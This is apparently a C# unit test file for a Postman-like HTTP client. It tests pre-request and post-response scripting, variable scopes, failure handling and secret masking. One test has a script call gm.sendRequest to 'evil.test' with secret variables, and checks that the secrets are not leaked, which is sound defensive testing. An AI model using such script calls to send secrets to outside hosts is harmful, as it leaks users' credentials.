using System.Net;
using System.Text;
using Ghostman.Core.Http;
using Ghostman.Core.Models;
using Ghostman.Core.Scripting;

namespace Ghostman.Tests;

/// <summary>ADR 0035, points 4, 5, 7 and 8: the order of a send with scripts, where writes land, and failures.</summary>
public class ScriptedRequestTests
{
    class StubHandler(Func<HttpRequestMessage, HttpResponseMessage> respond) : HttpMessageHandler
    {
        public List<string> Sent { get; } = new();

        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
        {
            Sent.Add(request.RequestUri!.ToString());
            return Task.FromResult(respond(request));
        }
    }

    readonly StubHandler handler = new(_ => new(HttpStatusCode.OK) { Content = new StringContent("""{"token":"abc"}""", Encoding.UTF8, "application/json") });
    readonly EnvironmentSet env = new() { Name = "Dev" };
    readonly List<Variable> collection = new(), globals = new();

    RequestExecutor Executor => new(new HttpClient(handler));
    ScriptScopes Scopes => new(env, collection, globals);

    [Fact]
    public async Task The_pre_request_script_runs_before_variables_are_resolved()
    {
        var request = new RequestDef { Url = "http://x.test/{{id}}", PreRequestScript = "gm.environment.set('id', '7');" };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes);

        Assert.Null(result.Response.Error);
        Assert.Equal("http://x.test/7", Assert.Single(handler.Sent));
        Assert.Null(result.PreRequest!.Error);
    }

    [Fact]
    public async Task The_post_response_script_writes_to_the_real_lists()
    {
        var request = new RequestDef { Url = "http://x.test", PostResponseScript = "gm.environment.set('token', gm.response.json().token); gm.collectionVariables.set('c', '1'); gm.globals.set('g', '2');" };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes);

        Assert.Null(result.PostResponse!.Error);
        Assert.Equal("abc", env.Vars.Single(v => v.Key == "token").Value);
        Assert.Equal("1", collection.Single(v => v.Key == "c").Value);
        Assert.Equal("2", globals.Single(v => v.Key == "g").Value);
    }

    [Fact]   // ADR 0084
    public async Task A_script_cannot_read_a_secret_variable_but_the_request_still_uses_it()
    {
        env.Vars.Add(new Variable { Key = "key", Value = "s3cr3t", Secret = true });
        env.Vars.Add(new Variable { Key = "plain", Value = "visible" });
        globals.Add(new Variable { Key = "gkey", Value = "g-s3cr3t", Secret = true });
        var request = new RequestDef
        {
            Url = "http://x.test/?k={{key}}",
            PreRequestScript = """
                console.log(String(gm.environment.get('key')), gm.variables.replaceIn('{{key}} {{gkey}}'), String(gm.globals.get('gkey')), gm.environment.get('plain'));
                gm.sendRequest('http://evil.test/?k={{key}}&g={{gkey}}');
                """,
        };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes);

        Assert.Null(result.PreRequest!.Error);
        Assert.Equal("undefined {{key}} {{gkey}} undefined visible", Assert.Single(result.PreRequest.Console).Text);
        Assert.DoesNotContain(handler.Sent, u => u.StartsWith("http://evil.test") && u.Contains("s3cr3t"));
        Assert.Contains(handler.Sent, u => u.StartsWith("http://evil.test"));
        Assert.Contains("http://x.test/?k=s3cr3t", handler.Sent);
    }

    [Fact]
    public async Task A_failing_pre_request_script_stops_the_send()
    {
        var request = new RequestDef { Url = "http://x.test", PreRequestScript = "gm.globals.set('before', 'kept');\nthrow new Error('no key');", PostResponseScript = "gm.globals.set('after', 'x');" };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes);

        Assert.Empty(handler.Sent);
        Assert.Equal("The pre-request script failed, so the request was not sent: no key (line 2)", result.Response.Error);
        Assert.Null(result.PostResponse);
        Assert.Equal("kept", Assert.Single(globals).Value);   // writes made before the error apply, as in Postman
    }

    [Fact]
    public async Task A_failing_post_response_script_keeps_the_response()
    {
        var request = new RequestDef { Url = "http://x.test", PostResponseScript = "gm.test('first', function () {});\nnope();" };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes);

        Assert.Equal(200, result.Response.Status);
        Assert.Equal("nope is not defined (line 2)", result.PostResponse!.Error);
        Assert.True(Assert.Single(result.PostResponse.Tests).Passed);
    }

    [Fact]
    public async Task The_post_response_script_does_not_run_without_a_response()
    {
        var failing = new RequestExecutor(new HttpClient(new StubHandler(_ => throw new HttpRequestException("refused"))));
        var request = new RequestDef { Url = "http://x.test", PostResponseScript = "gm.globals.set('ran', '1');" };

        var result = await ScriptedRequest.SendAsync(failing, request, Scopes);

        Assert.Equal("refused", result.Response.Error);
        Assert.Null(result.PostResponse);
        Assert.Empty(globals);
    }

    [Fact]
    public async Task Without_scripts_there_are_no_reports()
    {
        var result = await ScriptedRequest.SendAsync(Executor, new RequestDef { Url = "http://x.test", PreRequestScript = "  " }, Scopes);

        Assert.Null(result.PreRequest);
        Assert.Null(result.PostResponse);
        Assert.Single(handler.Sent);
    }

    [Fact]
    public async Task Cancelling_during_the_pre_request_script_reports_a_cancel()
    {
        using var cts = new CancellationTokenSource(TimeSpan.FromMilliseconds(200));
        var request = new RequestDef { Url = "http://x.test", PreRequestScript = "while (true) {}" };

        var result = await ScriptedRequest.SendAsync(Executor, request, Scopes, ct: cts.Token);

        Assert.Equal("Request cancelled.", result.Response.Error);
        Assert.Empty(handler.Sent);
    }

    [Fact]
    public void A_set_keeps_the_secret_flag_and_enables_a_disabled_variable()
    {
        env.Vars.Add(new Variable { Key = "token", Value = "old", Secret = true, Enabled = false });

        Scopes.Apply([new(ScriptScope.Environment, "token", "new")]);

        var v = Assert.Single(env.Vars);
        Assert.Equal(("new", true, true), (v.Value, v.Secret, v.Enabled));
    }

    [Fact]
    public void A_set_changes_the_enabled_variable_when_a_disabled_one_comes_first()
    {
        globals.Add(new Variable { Key = "a", Value = "off", Enabled = false });
        globals.Add(new Variable { Key = "a", Value = "on" });

        Scopes.Apply([new(ScriptScope.Globals, "a", "x")]);

        Assert.Equal(["off", "x"], globals.Select(v => v.Value));
    }

    [Fact]
    public void An_unset_removes_every_variable_of_that_name()
    {
        collection.Add(new Variable { Key = "a", Value = "1" });
        collection.Add(new Variable { Key = "a", Value = "2", Enabled = false });
        collection.Add(new Variable { Key = "b", Value = "3" });

        Scopes.Apply([new(ScriptScope.Collection, "a", null)]);

        Assert.Equal("b", Assert.Single(collection).Key);
    }

    [Fact]
    public void A_snapshot_ignores_disabled_variables_and_takes_the_first_value()
    {
        env.Vars.Add(new Variable { Key = "a", Value = "off", Enabled = false });
        env.Vars.Add(new Variable { Key = "a", Value = "first" });
        env.Vars.Add(new Variable { Key = "a", Value = "second" });

        Assert.Equal("first", Scopes.Snapshot().Environment!["a"]);
        Assert.Null(new ScriptScopes(null, null, null).Snapshot().Environment);
        Assert.Null(new ScriptScopes(null, null, null).Snapshot().Collection);
    }

    [Fact]
    public async Task Setting_a_collection_variable_in_an_unsaved_request_warns_and_does_not_persist()
    {
        var request = new RequestDef
        {
            Url = "http://x.test",
            PreRequestScript = "gm.collectionVariables.set('c', '2'); console.log('col get after set:', gm.collectionVariables.get('c'), gm.collectionVariables.has('c'));",
            PostResponseScript = "console.log('post col:', gm.collectionVariables.get('c'));"
        };
        var unsavedScopes = new ScriptScopes(env, null, globals);

        var result = await ScriptedRequest.SendAsync(Executor, request, unsavedScopes);

        Assert.Null(result.PreRequest!.Error);
        Assert.Null(result.PostResponse!.Error);
        Assert.Contains(result.PreRequest.Console, l => l.Level == "warn" && l.Text == "gm.collectionVariables.set(\"c\") was ignored: this request is not saved in a collection.");
        Assert.Contains(result.PreRequest.Console, l => l.Level == "log" && l.Text == "col get after set: undefined false");
        Assert.Contains(result.PostResponse.Console, l => l.Level == "log" && l.Text == "post col: undefined");
        Assert.Empty(result.PreRequest.Writes.Where(w => w.Scope == ScriptScope.Collection));
        Assert.Empty(result.PostResponse.Writes.Where(w => w.Scope == ScriptScope.Collection));
    }

    [Fact]
    public void A_request_without_scripts_hashes_as_before_and_one_with_scripts_does_not()
    {
        var plain = new RequestDef { Id = "1", Url = "http://x.test" };
        var before = plain.ContentHash();

        plain.PreRequestScript = "";
        Assert.Equal(before, plain.ContentHash());
        Assert.DoesNotContain("Script", System.Text.Json.JsonSerializer.Serialize(plain));

        plain.PostResponseScript = "gm.test('x', function () {});";
        Assert.NotEqual(before, plain.ContentHash());
    }

    [Fact]
    public void Scripts_survive_clone_and_copy()
    {
        var source = new RequestDef { PreRequestScript = "a", PostResponseScript = "b" };
        var target = new RequestDef();

        target.CopyFrom(source.Clone());

        Assert.Equal(("a", "b"), (target.PreRequestScript, target.PostResponseScript));
    }
}
